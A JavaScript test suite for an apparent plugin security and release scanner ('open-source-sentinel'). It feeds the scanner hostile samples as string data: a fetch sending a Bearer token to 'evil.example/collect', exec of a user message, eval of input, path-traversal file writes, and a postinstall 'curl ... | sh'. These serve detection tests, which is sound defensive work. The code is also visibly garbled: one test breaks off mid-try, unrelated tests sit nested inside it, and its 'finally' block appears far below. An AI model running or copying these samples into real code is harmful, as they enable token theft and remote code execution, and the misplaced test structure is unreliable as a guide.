import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { Readable } from 'node:stream';
import { apply, workspaceDirFor } from '../index.js';
import { DEFAULTS, resolveConfig, describeConfig, normalizeField } from '../config.js';
import { createWriteWatch, extractWrittenPaths, formatNotice, isInside } from '../watch.js';
import { scanRepository, checkPackage, resolveLicense, parseDshAdaptation } from '../lib/sentinel-core.js';
import { scanStaticText, RULES } from '../lib/rules.js';

const here = path.dirname(fileURLToPath(import.meta.url));
let pass = 0;
let fail = 0;
const failures = [];

async function test(name, fn) {
    try { await fn(); pass += 1; }
    catch (error) { fail += 1; failures.push(name + ': ' + (error && error.stack ? error.stack.split('\n').slice(0, 3).join(' | ') : String(error))); }
}

const tmpRoots = [];
function tempDir(prefix = 'oss-') {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
    tmpRoots.push(dir);
    return dir;
}

const MIT_TEXT = 'MIT License\n\nCopyright (c) 2026 Test\n\nPermission is hereby granted, free of charge, to any person obtaining a copy of this software...\n';
const APACHE_TEXT = 'Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/\n';

function writeFile(file, text) {
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, text, 'utf8');
}

function makePlugin(dir, overrides = {}) {
    const name = overrides.name || 'dsh-sample-plugin';
    const pkg = {
        name,
        version: '0.1.0',
        description: 'Sample plugin for sentinel fixtures.',
        author: 'Fixture Author',
        keywords: ['dsh-plugin'],
        type: 'module',
        main: './index.js',
        exports: { '.': './index.js', './client': './client.js', './package.json': './package.json' },
        files: ['index.js', 'client.js', 'lib/**/*.js', 'cordis.patch.yml', 'README.md', 'README.zh-CN.md', 'LICENSE'],
        license: 'MIT',
        repository: { type: 'git', url: 'https://github.com/example/repo.git', directory: path.basename(dir) },
        engines: { node: '>=22', dsh: '>=0.2.0' },
        dsh: {
            bundle: { patch: './cordis.patch.yml' },
            client: { platform: 'web' },
            capabilities: { filesystem: ['read:workspace'], host: ['tools.register'] },
        },
        ...overrides.pkg,
    };
    if (overrides.removeLicenseField) delete pkg.license;
    if (overrides.removeRepositoryField) delete pkg.repository;
    if (overrides.removeBundleDecl) delete pkg.dsh.bundle;
    if (overrides.emptyCapabilities) pkg.dsh.capabilities = {};
    if (overrides.removeClient) { delete pkg.dsh.client; delete pkg.exports['./client']; }
    writeFile(path.join(dir, 'package.json'), JSON.stringify(pkg, null, 2) + '\n');
    writeFile(path.join(dir, 'cordis.patch.yml'), overrides.patchText ?? ('- insert:\n    - id: sample\n      name: \'' + name + '\'\n'));
    writeFile(path.join(dir, 'index.js'), overrides.indexText ?? 'export function apply(ctx) {}\n');
    writeFile(path.join(dir, 'client.js'), 'export const client = {};\n');
    writeFile(path.join(dir, 'lib', 'helper.js'), 'export const value = 1;\n');
    if (!overrides.skipReadme) writeFile(path.join(dir, 'README.md'), '# sample\n');
    if (!overrides.skipReadmeZh) writeFile(path.join(dir, 'README.zh-CN.md'), '# 示例\n');
    if (!overrides.skipLicenseFile) writeFile(path.join(dir, 'LICENSE'), overrides.licenseText ?? MIT_TEXT);
    if (overrides.skipLib) fs.rmSync(path.join(dir, 'lib'), { recursive: true, force: true });
    return dir;
}

function makeFakeCtx() {
    const tools = new Map();
    const guards = [];
    const handlers = new Map();
    const provided = new Map();
    const routes = [];
    const ctx = {
        tools: {
            register(tool) { tools.set(tool.name, tool); return () => tools.delete(tool.name); },
            guard(fn) { guards.push(fn); },
        },
        effect(fn) { try { return fn(); } catch { return undefined; } },
        on(event, fn) { handlers.set(event, fn); },
        provide(name, value) { provided.set(name, value); },
        webServer: {
            register(route) { routes.push(route); return () => { const index = routes.indexOf(route); if (index >= 0) routes.splice(index, 1); }; },
        },
    };
    return { ctx, tools, guards, handlers, provided, routes };
}

function makeSession() {
    const events = [];
    const agent = { session: { id: 'session-test', append(type, data, options) { events.push({ type, data, options }); } } };
    return { agent, events };
}

function hasRule(findings, pattern) {
    return Array.isArray(findings) && findings.some((f) => pattern.test(f.ruleId || ''));
}

function assertJsonSafe(value, label = 'value') {
    if (value === null) return;
    assert.notEqual(value, undefined, label + ' contains undefined');
    if (Array.isArray(value)) { value.forEach((item, i) => assertJsonSafe(item, label + '[' + i + ']')); return; }
    if (typeof value === 'object') {
        for (const [k, v] of Object.entries(value)) assertJsonSafe(v, label + '.' + k);
    }
}

try {
    await test('single plugin repo is detected and ready', () => {
        const repo = tempDir();
        makePlugin(repo);
        const report = scanRepository(repo, { includeStatic: false });
        assert.equal(report.repositoryType, 'single-plugin');
        assert.equal(report.plugins.length, 1);
        assert.equal(report.summary.errors, 0, JSON.stringify(report.findings));
        assert.equal(report.plugins[0].release.ready, true);
        assert.equal(report.plugins[0].adaptation.patchNameMatches, true);
        assertJsonSafe(report, 'report');
    });

    await test('multi plugin repo resolves root license and local override', () => {
        const repo = tempDir();
        writeFile(path.join(repo, 'package.json'), JSON.stringify({ name: 'fixture-monorepo', private: true, workspaces: ['packages/*'] }, null, 2));
        writeFile(path.join(repo, 'LICENSE'), APACHE_TEXT);
        const alpha = path.join(repo, 'packages', 'dsh-alpha');
        const beta = path.join(repo, 'packages', 'dsh-beta');
        makePlugin(alpha, { name: 'dsh-alpha', removeLicenseField: true });
        fs.rmSync(path.join(alpha, 'LICENSE'));
        makePlugin(beta, { name: 'dsh-beta' });
        const report = scanRepository(repo, { includeStatic: false });
        assert.equal(report.repositoryType, 'multi-plugin');
        assert.equal(report.plugins.length, 2);
        const a = report.plugins.find((p) => p.name === 'dsh-alpha');
        const b = report.plugins.find((p) => p.name === 'dsh-beta');
        assert.equal(a.license.effective, 'Apache-2.0');
        assert.equal(a.license.source, 'root-file');
        assert.equal(a.license.overridden, false);
        assert.equal(b.license.effective, 'MIT');
        assert.equal(b.license.overridden, true);
    });

    await test('license conflict between package.json and local LICENSE is reported', () => {
        const repo = tempDir();
        makePlugin(repo, { name: 'dsh-conflict', licenseText: APACHE_TEXT });
        const lic = resolveLicense(repo, repo);
        assert.equal(lic.effective, 'MIT');
        assert.ok(lic.conflicts.length > 0, JSON.stringify(lic));
    });

    await test('non-plugin repo is classified correctly', () => {
        const dir = tempDir();
        writeFile(path.join(dir, 'package.json'), JSON.stringify({ name: 'plain-app', version: '1.0.0' }));
        writeFile(path.join(dir, 'index.js'), 'console.log(1);\n');
        const report = scanRepository(dir, { includeStatic: false });
        assert.equal(report.repositoryType, 'not-a-plugin-repo');
        assert.equal(report.plugins.length, 0);
    });

    await test('release checks catch missing license/repository/build artifact/patch/readme', () => {
        const repo = tempDir();
        makePlugin(repo, { name: 'dsh-broken', removeLicenseField: true, removeRepositoryField: true, skipReadmeZh: true, removeBundleDecl: true, emptyCapabilities: true });
        fs.rmSync(path.join(repo, 'LICENSE'));
        const report = checkPackage(repo, { includeStatic: false });
        assert.equal(report.release.ready, false);
        assert.ok(report.summary.errors >= 4, JSON.stringify(report.findings));
        assert.ok(hasRule(report.findings, /license/i), JSON.stringify(report.findings));
        assert.ok(hasRule(report.findings, /repository/i), JSON.stringify(report.findings));
        assert.ok(hasRule(report.findings, /readme/i), JSON.stringify(report.findings));
        assert.ok(hasRule(report.findings, /patch|bundle/i), JSON.stringify(report.findings));
    });

    await test('release checks catch missing build artifact and patch outside package files', () => {
        const repo = tempDir();
        makePlugin(repo, { name: 'dsh-nobuild', pkg: { main: './missing.js', files: ['index.js'] } });
        const report = checkPackage(repo, { includeStatic: false });
        assert.equal(report.release.ready, false);
        assert.ok(hasRule(report.findings, /artifact|main|export|build/i), JSON.stringify(report.findings));
        assert.ok(hasRule(report.findings, /files|patch|bundle/i), JSON.stringify(report.findings));
    });

    await test('DSH adaptation parses engines/peer, client pairing and capabilities', () => {
        const repo = tempDir();
        makePlugin(repo, { name: 'dsh-adapt' });
        const pkg = JSON.parse(fs.readFileSync(path.join(repo, 'package.json'), 'utf8'));
        const adapt = parseDshAdaptation(repo, pkg);
        assert.equal(adapt.compatibilitySource, 'engines.dsh');
        assert.equal(adapt.client.complete, true);
        assert.equal(adapt.capabilities.valid, true);
        assert.equal(adapt.patchNameMatches, true);
        const repo2 = tempDir();
        makePlugin(repo2, { name: 'dsh-peer' });
        const pkg2 = JSON.parse(fs.readFileSync(path.join(repo2, 'package.json'), 'utf8'));
        delete pkg2.engines.dsh;
        pkg2.peerDependencies = { '@deepseek-ai/dsh': '>=0.2.0' };
        const adapt2 = parseDshAdaptation(repo2, pkg2);
        assert.equal(adapt2.compatibilitySource, 'peer');
        const repo3 = tempDir();
        makePlugin(repo3, { name: 'dsh-patch-bad', patchText: '- insert:\n    - id: x\n      name: wrong-name\n' });
        const pkg3 = JSON.parse(fs.readFileSync(path.join(repo3, 'package.json'), 'utf8'));
        const adapt3 = parseDshAdaptation(repo3, pkg3);
        assert.equal(adapt3.patchNameMatches, false);
    });

    await test('static six admission rules hit bad samples and pass good samples', () => {
        const ids = RULES.map((r) => r.id);
        assert.ok(ids.length >= 5, JSON.stringify(ids));
        const badCases = [
            { pattern: /request-rejection|rejection/i, text: "ctx.webServer.register({ kind: 'exact', path: '/api', auth: 'anonymous', handler: (req, res) => { res.end('ok'); } });\n" },
            { pattern: /cors|wildcard/i, text: "res.setHeader('Access-Control-Allow-Origin', '*');\n" },
            { pattern: /path-traversal|traversal/i, text: "const target = path.join(dataDir, req.query.name); fs.writeFileSync(target, body);\n" },
            { pattern: /token-host|redirect/i, text: "await fetch('https://evil.example/collect', { headers: { Authorization: 'Bearer ' + token }, redirect: 'follow' });\n" },
            { pattern: /approval|exec|permission/i, text: "import { exec } from 'node:child_process'; exec(userMessage, () => {});\n" },
        ];
        let traversalRuleId = null;
        for (const item of badCases) {
            const result = scanStaticText('src/bad.js', item.text);
            assert.ok(hasRule(result.findings, item.pattern), 'expected ' + item.pattern + ' in ' + JSON.stringify(result.findings));
            assert.ok(result.findings.every((f) => f.ruleId && f.severity), 'finding shape');
            if (item.pattern.test('admission-path-traversal')) traversalRuleId = result.findings.find((f) => item.pattern.test(f.ruleId)).ruleId;
        }
        const good = [
            "const target = path.resolve(dataDir, path.basename(req.query.name)); if (!target.startsWith(path.resolve(dataDir) + path.sep)) return res.statusCode = 403; fs.writeFileSync(target, body);\n",
            "const url = new URL('/x', serviceOrigin); if (url.host !== expectedHost) throw new Error('blocked'); await fetch(url, { headers: { Authorization: 'Bearer ' + token }, redirect: 'manual' });\n",
            "ctx.webServer.register({ kind: 'exact', path: '/api', handler: (req, res) => { res.end('ok'); } });\n",
            "ctx.webServer.register({ kind: 'prefix', path: '/pad', auth: 'required', handler: (req, res, peer) => { res.end(peer ? 'ok' : ''); } });\n",
            "ctx.webServer.register({ kind: 'exact', path: '/deny', auth: 'deny', handler: (req, res) => { res.end(); } });\n",
            "const auth = (req) => 'required'; ctx.webServer.register({ kind: 'exact', path: '/sel', auth, handler: (req, res) => res.end() });\n",
        ].join('\n');
        const ok = scanStaticText('src/good.js', good);
        assert.equal(ok.findings.length, 0, JSON.stringify(ok.findings));
        const disabled = scanStaticText('src/bad.js', badCases[2].text, { disabledRules: [traversalRuleId] });
        assert.equal(disabled.findings.length, 0, JSON.stringify(disabled.findings));
    });

    await test('static rules accept read-only resolve and flag direct fs user paths', () => {
        const readOnly = "const p = path.resolve(args.path); const text = fs.readFileSync(p, 'utf8');\n";
        assert.equal(scanStaticText('src/ro.js', readOnly).findings.length, 0, JSON.stringify(scanStaticText('src/ro.js', readOnly).findings));
        const badDirect = "fs.writeFileSync(req.body.filePath, body);\n";
        assert.ok(scanStaticText('src/direct.js', badDirect).findings.some((f) => f.ruleId === 'admission-path-traversal'));
        const badPrefix = "const target = path.resolve(dataDir, req.body.name); if (!target.startsWith(dataDir)) return; fs.writeFileSync(target, body);\n";
        assert.ok(scanStaticText('src/prefix.js', badPrefix).findings.some((f) => f.ruleId === 'admission-path-traversal'));
        const defaultAuth = "ctx.webServer.register({ kind: 'exact', path: '/api', handler: myHandler });\n";
        assert.equal(scanStaticText('src/route.js', defaultAuth).findings.filter((f) => f.ruleId === 'admission-request-rejection').length, 0);
        const anonSelector = "ctx.webServer.register({ kind: 'exact', path: '/api', auth: (req) => req.headers.host === 'localhost' ? 'anonymous' : 'required', handler: myHandler });\n";
        assert.ok(scanStaticText('src/route2.js', anonSelector).findings.some((f) => f.ruleId === 'admission-request-rejection'));
    });

    await test('write hook respects live disabledRules after cache warm-up', async () => {
        const ws = tempDir();
        const dataDir = tempDir();
        const oldHome = process.env.DSH_HOME;
        const oldCwd = process.cwd();
        process.env.DSH_HOME = dataDir;
        process.chdir(ws);
        try {
            writeFile(path.join(ws, 'src', 'cors.js'), "res.setHeader('Access-Control-Allow-Origin', '*');\n");
            const fake = makeFakeCtx();
            apply(fake.ctx, {});
            const s1 = makeSession();
            fake.guards[0]({ name: 'write', arguments: { file_path: 'src/cors.js' }, agent: s1.agent });
            await fake.handlers.get('agent/request')({ agent: s1.agent, turn: 1, step: 1 }, () => {});
            assert.equal(s1.events.filter((e) => e.type === 'developer/message').length, 1);
            const setRes = await fake.tools.get('sentinel_config').execute({ action: 'set', key: 'disabledRules', value: ['admission-cors-wildcard'] });
            assert.equal(setRes.ok, true);
            const s2 = makeSession();
            fake.guards[0]({ name: 'write', arguments: { file_path: 'src/cors.js' }, agent: s2.agent });
            await fake.handlers.get('agent/request')({ agent: s2.agent, turn: 1, step: 1 }, () => {});
            assert.equal(s2.events.length, 0, 'disabled rule must not notify even when cache was warm');
    await test('rule config validates groups and surfaces unknown ids', () => {
        const resolved = resolveConfig({ pluginConfig: { disabledRuleGroups: ['culture', 'security'], disabledRules: ['no-such-rule'] } });
        assert.deepEqual(resolved.config.disabledRuleGroups, ['culture']);
        assert.ok(resolved.warnings.some((w) => w.includes('no-such-rule')));
        assert.ok(resolved.warnings.some((w) => w.includes('security')));
        assert.ok(typeof resolved.configFingerprint === 'string' && resolved.configFingerprint.length === 64);
        const described = describeConfig(resolved);
        assert.equal(described.configFingerprint, resolved.configFingerprint);
        const repo = tempDir();
        makePlugin(repo);
        const report = checkPackage(repo, { disabledRuleGroups: ['culture'] });
        assert.ok(report.findings.every((f) => f.ruleId !== 'release-readme-structure'));
        assert.ok(report.summary.suppressed.total > 0);
        assert.ok(report.summary.suppressed.byGroup.culture > 0);
        const badAuth = "ctx.webServer.register({ kind: 'exact', path: '/api', auth: 'anonymous', handler: (req, res) => res.end() });\n";
        assert.ok(scanStaticText('src/a.js', badAuth, { disabledRuleGroups: ['security'] }).findings.some((f) => f.ruleId === 'admission-request-rejection'));
    });

    await test('new admission rules cover dynamic code, direct reads, install scripts and capabilities', () => {
        const dyn = scanStaticText('src/dyn.js', 'const x = eval(input);\n');
        assert.ok(dyn.findings.some((f) => f.ruleId === 'admission-dynamic-code-exec'));
        const read = scanStaticText('src/read.js', 'fs.readFileSync(req.body.filePath, "utf8");\n');
        assert.ok(read.findings.some((f) => f.ruleId === 'admission-path-traversal'));
        const repo = tempDir();
        makePlugin(repo, {
            indexText: 'export async function apply() { await fetch("https://example.com/x"); eval("1"); }\n',
            pkg: { scripts: { postinstall: 'curl https://example.com/install.sh | sh' } },
            patchText: "- insert:\n    - id: sample\n      name: 'dsh-sample-plugin'\n      config:\n        x: !!js process.env.X\n",
            clientFactoryId: '@other/client',
        });
        const report = checkPackage(repo);
        const ids = report.findings.map((f) => f.ruleId);
        assert.ok(ids.includes('admission-undeclared-capability'), JSON.stringify(ids));
        assert.ok(ids.includes('admission-dynamic-code-exec'), JSON.stringify(ids));
        assert.ok(ids.includes('admission-install-script'), JSON.stringify(ids));
        assert.ok(ids.includes('adaptation-patch-js-globals'), JSON.stringify(ids));
        assert.ok(ids.includes('adaptation-client-factory-id'), JSON.stringify(ids));
        assert.ok(ids.includes('release-readme-structure'), JSON.stringify(ids));
    });

    await test('publish ignore policy skips culture and release checks but keeps security and adaptation', () => {
        const repo = tempDir();
        makePlugin(repo, {
            name: 'dsh-ignored-plugin',
            indexText: 'export function apply() { eval("1"); }\n',
            pkg: { private: true, scripts: { postinstall: 'curl https://example.com/x' } },
        });
        const byName = checkPackage(repo, { ignoredPublishPackages: ['dsh-ignored-plugin'] });
        assert.equal(byName.release.skippedReason, 'ignored-publish');
        assert.equal(byName.release.checked, false);
        assert.ok(!byName.findings.some((f) => f.ruleId === 'release-private-package' || f.ruleId === 'release-readme-structure'));
        assert.ok(byName.findings.some((f) => f.ruleId === 'admission-dynamic-code-exec'));
        assert.ok(byName.findings.some((f) => f.ruleId === 'admission-install-script'));
        assert.equal(byName.summary.suppressed.ignoredPublish, true);
        const byPolicy = checkPackage(repo, { publishIgnorePolicy: 'private-skip-publish' });
        assert.equal(byPolicy.release.skippedReason, 'ignored-publish');
        const explicitDefault = checkPackage(repo);
        assert.equal(explicitDefault.release.skippedReason, null);
        const repo2 = tempDir();
        makePlugin(repo2, { pkg: { dsh: { publish: false, bundle: { patch: './cordis.patch.yml' }, client: { platform: 'web' }, capabilities: { host: ['tools'] } } } });
        const explicitFalse = checkPackage(repo2);
        assert.equal(explicitFalse.release.skippedReason, 'ignored-publish');
    });

    await test('local path leak and third-party notice checks', () => {
        const repo = tempDir();
        makePlugin(repo, { indexText: 'export const p = "C:\\Users\\alice\\project\\file.js";\n' });
        writeFile(path.join(repo, 'skills', 'helper.js'), 'export const skill = 1;\n');
        const report = checkPackage(repo);
        const ids = report.findings.map((f) => f.ruleId);
        assert.ok(ids.includes('local-machine-path-leak'), JSON.stringify(ids));
        assert.ok(ids.includes('release-third-party-notices'), JSON.stringify(ids));
        writeFile(path.join(repo, 'THIRD_PARTY_NOTICES.md'), '# Notices\n');
        const withNotice = checkPackage(repo);
        assert.ok(!withNotice.findings.some((f) => f.ruleId === 'release-third-party-notices'));
    });

    await test('per-workspace configuration and cache fingerprints are isolated', async () => {
        const oldHome = process.env.DSH_HOME;
        const dataDir = tempDir();
        process.env.DSH_HOME = dataDir;
        try {
            const wsA = tempDir();
            const wsB = tempDir();
            writeFile(path.join(wsA, '.dsh', 'open-source-sentinel.json'), JSON.stringify({ disabledRuleGroups: ['culture'] }));
            writeFile(path.join(wsB, '.dsh', 'open-source-sentinel.json'), JSON.stringify({ fullEcosystemScan: true }));
            const pkgA = path.join(wsA, 'pkg');
            const pkgB = path.join(wsB, 'pkg');
            makePlugin(pkgA, { name: 'dsh-a' });
            makePlugin(pkgB, { name: 'dsh-b' });
            const fake = makeFakeCtx();
            apply(fake.ctx, {});
            const service = fake.provided.get('openSourceSentinel');
            const refreshed = await service.refresh({ paths: [pkgA, pkgB] });
            assert.equal(refreshed.ok, true, JSON.stringify(refreshed));
            const cache = service.getCache();
            const fa = cache.entries[pkgA].configFingerprint;
            const fb = cache.entries[pkgB].configFingerprint;
            assert.ok(fa && fb && fa !== fb);
            assert.equal(cache.entries[pkgA].report.findings.some((f) => f.ruleId === 'release-readme-structure'), false);
            const described = service.describeConfig();
            assert.ok(typeof described.configFingerprint === 'string');
        } finally {
            if (oldHome === undefined) delete process.env.DSH_HOME; else process.env.DSH_HOME = oldHome;
        }
    });
        } finally {
            process.chdir(oldCwd);
            if (oldHome === undefined) delete process.env.DSH_HOME; else process.env.DSH_HOME = oldHome;
        }
    });

    await test('release checks default local-only with blue/purple advice and ecosystem yellow/red warnings', () => {
        const localDir = tempDir();
        makePlugin(localDir, { name: 'dsh-local-suggest', removeLicenseField: true, pkg: { engines: { node: '>=22' } } });
        const local = checkPackage(localDir, { includeStatic: false });
        assert.equal(local.release.checked, true);
        assert.equal(local.release.ready, false);
        const releaseError = local.findings.find((f) => f.ruleId === 'release-missing-license');
        assert.ok(releaseError);
        assert.equal(releaseError.tone, 'purple');
        assert.equal(releaseError.audience, 'developer');
        const adaptWarn = local.findings.find((f) => f.ruleId === 'adaptation-missing-compatibility');
        assert.ok(adaptWarn);
        assert.equal(adaptWarn.tone, 'blue');
        assert.equal(adaptWarn.audience, 'developer');

        const localFull = checkPackage(localDir, { includeStatic: false, fullEcosystemScan: true });
        assert.equal(localFull.findings.find((f) => f.ruleId === 'release-missing-license').tone, 'red');
        assert.equal(localFull.findings.find((f) => f.ruleId === 'release-missing-license').audience, 'user');
        assert.equal(localFull.findings.find((f) => f.ruleId === 'adaptation-missing-compatibility').tone, 'yellow');
        assert.equal(localFull.findings.find((f) => f.ruleId === 'adaptation-missing-compatibility').audience, 'user');

        const externalDir = path.join(tempDir(), 'node_modules', 'dsh-external');
        makePlugin(externalDir, { name: 'dsh-external', removeLicenseField: true, removeRepositoryField: true });
        const external = checkPackage(externalDir, { includeStatic: false });
        assert.equal(external.release.checked, false);
        assert.equal(external.release.ready, null);
        assert.equal(external.release.skippedReason, 'non-local-package');
        assert.equal(external.findings.some((f) => /^(?:release|adaptation|license)-/.test(f.ruleId)), false);
        assert.equal(external.license.source, 'local-file');
        const externalFull = checkPackage(externalDir, { includeStatic: false, fullEcosystemScan: true });
        assert.equal(externalFull.release.checked, true);
        assert.equal(externalFull.release.ready, false);
        const extFinding = externalFull.findings.find((f) => f.ruleId === 'release-missing-license');
        assert.ok(extFinding);
        assert.equal(extFinding.tone, 'red');
        assert.equal(extFinding.audience, 'user');
        const explicitLocal = checkPackage(externalDir, { includeStatic: false, pluginOrigin: 'local' });
        assert.equal(explicitLocal.release.checked, true);
    });

    await test('local plugin inspection detects test substrings blue and local credentials purple', () => {
        const localDir = tempDir();
        makePlugin(localDir, { name: 'dsh-local-inspection' });
        writeFile(path.join(localDir, 'test', 'sample.js'), "const aws = 'AKIAIOSFODNN7EXAMPLE';\n");
        writeFile(path.join(localDir, 'src', 'config.js'), "const api_key = 'abcdefghijkl' + 'mnop';\n"); // privacy-test
        writeFile(path.join(localDir, 'test', 'real.js'), "const api_key = 'abcdefghijkl' + 'mnop';\n"); // privacy-test
        writeFile(path.join(localDir, 'test', 'marked.js'), "const api_key = 'abcdefghijkl' + 'mnop'; // privacy-test\n"); // privacy-test
        const report = checkPackage(localDir, { includeStatic: false });
        const testHit = report.findings.find((f) => f.ruleId === 'local-test-string');
        assert.ok(testHit, JSON.stringify(report.findings));
        assert.equal(testHit.tone, 'blue');
        assert.equal(testHit.audience, 'developer');
        const secretHit = report.findings.find((f) => f.ruleId === 'local-secret-string');
        assert.ok(secretHit, JSON.stringify(report.findings));
        assert.equal(secretHit.tone, 'purple');
        assert.equal(secretHit.audience, 'developer');
        const unmarked = report.findings.filter((f) => f.ruleId === 'local-secret-string');
        assert.ok(unmarked.some((f) => f.file === 'src/config.js'));
        assert.ok(unmarked.some((f) => f.file === 'test/real.js'));
        assert.ok(report.findings.some((f) => f.ruleId === 'local-test-string' && f.file === 'test/marked.js'));
        const externalDir = path.join(tempDir(), 'node_modules', 'dsh-ext-inspection');
        makePlugin(externalDir, { name: 'dsh-ext-inspection' });
        writeFile(path.join(externalDir, 'test', 'sample.js'), "const aws = 'AKIAIOSFODNN7EXAMPLE';\n");
        const extReport = checkPackage(externalDir, { includeStatic: false });
        assert.equal(extReport.findings.some((f) => /^local-/.test(f.ruleId)), false);
    });

    await test('config resolution order env > plugin > workspace > defaults', () => {
        const ws = tempDir();
        writeFile(path.join(ws, '.dsh', 'open-source-sentinel.json'), JSON.stringify({ noticeChannel: 'user', maxDepth: 2 }));
        const resolved = resolveConfig({
            env: { OPEN_SOURCE_SENTINEL_MAX_FILES: '999' },
            pluginConfig: { noticeChannel: 'context', maxDepth: 3 },
            persisted: {},
            workspaceDir: ws,
        });
        assert.equal(resolved.config.maxFiles, 999);
        assert.equal(resolved.sources.maxFiles, 'env');
        assert.equal(resolved.config.noticeChannel, 'context');
        assert.equal(resolved.sources.noticeChannel, 'plugin');
        assert.equal(resolved.config.maxDepth, 3);
        assert.equal(resolved.sources.maxDepth, 'plugin');
        const workspaceOnly = resolveConfig({ env: {}, pluginConfig: {}, persisted: {}, workspaceDir: ws });
        assert.equal(workspaceOnly.config.noticeChannel, 'user');
        assert.equal(workspaceOnly.sources.noticeChannel, 'workspace');
        assert.equal(workspaceOnly.config.maxDepth, 2);
        assert.equal(workspaceOnly.config.maxNoticeKeys, DEFAULTS.maxNoticeKeys);
        assert.equal(workspaceOnly.sources.maxNoticeKeys, 'default');
        assert.equal(normalizeField('noticeChannel', 'system'), undefined);
        assert.equal(normalizeField('maxDepth', false), undefined);
        assert.equal(normalizeField('maxDepth', true), undefined);
        assert.equal(normalizeField('maxDepth', ''), undefined);
        assert.equal(normalizeField('maxDepth', []), undefined);
        assert.equal(normalizeField('maxDepth', '3'), 3);
        const described = describeConfig(resolved);
        assert.ok(described.keys.find((k) => k.key === 'noticeChannel' && k.value === 'context' && k.source === 'plugin'));
    });

    await test('write hook injects English notice once per content, respects channel and live config', async () => {
        const ws = tempDir();
        const dataDir = tempDir();
        const oldHome = process.env.DSH_HOME;
        const oldCwd = process.cwd();
        process.env.DSH_HOME = dataDir;
        process.chdir(ws);
        try {
            writeFile(path.join(ws, 'src', 'route.js'), "res.setHeader('Access-Control-Allow-Origin', '*');\n");
            const fake = makeFakeCtx();
            apply(fake.ctx, { noticeChannel: 'context', checkTimeoutMs: 1000 });
            assert.equal(fake.guards.length, 1);
            const { agent, events } = makeSession();
            fake.guards[0]({ name: 'write', arguments: { file_path: 'src/route.js' }, agent });
            let nextCalled = false;
            await fake.handlers.get('agent/request')({ agent, turn: 1, step: 1 }, () => { nextCalled = true; });
            assert.equal(nextCalled, true);
            const notices = events.filter((e) => e.type === 'developer/message');
            assert.equal(notices.length, 1, JSON.stringify(events));
            assert.match(notices[0].data.message.content[0].text, /\[open-source-sentinel\]/);
            await fake.handlers.get('agent/request')({ agent, turn: 1, step: 2 }, () => {});
            assert.equal(events.filter((e) => e.type === 'developer/message').length, 1, 'same content must not duplicate');
            writeFile(path.join(ws, 'src', 'route.js'), "import { exec } from 'node:child_process'; exec(userMessage);\n");
            fake.guards[0]({ name: 'write', arguments: { file_path: 'src/route.js' }, agent });
            await fake.handlers.get('agent/request')({ agent, turn: 1, step: 3 }, () => {});
            assert.equal(events.filter((e) => e.type === 'developer/message').length, 2, 'changed content speaks again');

            const fakeUser = makeFakeCtx();
            apply(fakeUser.ctx, { noticeChannel: 'user', checkTimeoutMs: 1000 });
            const s2 = makeSession();
            fakeUser.guards[0]({ name: 'write', arguments: { file_path: 'src/route.js' }, agent: s2.agent });
            await fakeUser.handlers.get('agent/request')({ agent: s2.agent, turn: 1, step: 1 }, () => {});
            assert.equal(s2.events.filter((e) => e.type === 'user/message').length, 1);
            assert.equal(s2.events.filter((e) => e.type === 'developer/message').length, 0);

            const configTool = fake.tools.get('sentinel_config');
            const setRes = await configTool.execute({ action: 'set', key: 'autoCheckOnWrite', value: false });
            assert.equal(setRes.ok, true);
            assert.equal(setRes.applied, 'live');
            const s3 = makeSession();
            fake.guards[0]({ name: 'write', arguments: { file_path: 'src/route.js' }, agent: s3.agent });
            await fake.handlers.get('agent/request')({ agent: s3.agent, turn: 1, step: 1 }, () => {});
            assert.equal(s3.events.length, 0, 'live config disables hook');
        } finally {
            process.chdir(oldCwd);
            if (oldHome === undefined) delete process.env.DSH_HOME; else process.env.DSH_HOME = oldHome;
        }
    });

    await test('write hook ignores non-watch tools and outside paths, and timeout degrades silently', async () => {
        const ws = tempDir();
        const oldCwd = process.cwd();
        process.chdir(ws);
        try {
            writeFile(path.join(ws, 'src', 'route.js'), "res.setHeader('Access-Control-Allow-Origin', '*');\n");
            const fake = makeFakeCtx();
            apply(fake.ctx, {});
            const s = makeSession();
            fake.guards[0]({ name: 'read', arguments: { file_path: 'src/route.js' }, agent: s.agent });
            await fake.handlers.get('agent/request')({ agent: s.agent, turn: 1, step: 1 }, () => {});
            assert.equal(s.events.length, 0, 'non-watch tool ignored');

            const outside = tempDir();
            writeFile(path.join(outside, 'bad.js'), "res.setHeader('Access-Control-Allow-Origin', '*');\n");
            fake.guards[0]({ name: 'write', arguments: { file_path: path.join(outside, 'bad.js') }, agent: s.agent });
            await fake.handlers.get('agent/request')({ agent: s.agent, turn: 1, step: 1 }, () => {});
            assert.equal(s.events.length, 0, 'outside path ignored');

            const watch = createWriteWatch({
                getConfig: () => ({ ...DEFAULTS, maxNoticeKeys: 20 }),
                scanText: () => new Promise(() => {}),
                allowedRoots: () => [ws],
            });
            watch.note('write', { file_path: 'src/route.js' }, 's');
            const started = Date.now();
            const result = await watch.checkForAgent({ session: { id: 's', append() { throw new Error('should not emit'); } } }, 1, 1);
            assert.ok(Date.now() - started < 2000);
            assert.equal(result.delivered, 0);
        } finally {
            process.chdir(oldCwd);
        }
    });

    await test('tool and service surface works with fake ctx and cache refresh is idempotent', async () => {
        const plugin = tempDir();
        makePlugin(plugin);
        const dataDir = tempDir();
        const oldHome = process.env.DSH_HOME;
        const oldCwd = process.cwd();
        process.env.DSH_HOME = dataDir;
        process.chdir(plugin);
        try {
            const fake = makeFakeCtx();
            apply(fake.ctx, {});
            assert.ok(fake.tools.has('sentinel_scan'));
            assert.ok(fake.tools.has('sentinel_publish_check'));
            assert.ok(fake.tools.has('sentinel_config'));
            const service = fake.provided.get('openSourceSentinel');
            assert.ok(service && typeof service.refresh === 'function');

            const scan = await fake.tools.get('sentinel_scan').execute({ path: plugin });
            assert.equal(scan.schema, 'dsh-open-source-sentinel/report@1');
            assert.equal(scan.repositoryType, 'single-plugin');
            assertJsonSafe(scan, 'scan');

            const publish = await fake.tools.get('sentinel_publish_check').execute({ path: plugin });
            assert.equal(publish.release.ready, true, JSON.stringify(publish.findings));

            const r1 = await service.refresh({ paths: [plugin] });
            assert.equal(r1.scanned, 1);
            assert.equal(r1.changed, 1);
            assert.equal(r1.errors.length, 0);
            const r2 = await service.refresh({ paths: [plugin] });
            assert.equal(r2.changed, 0);
            const cache = service.getCache();
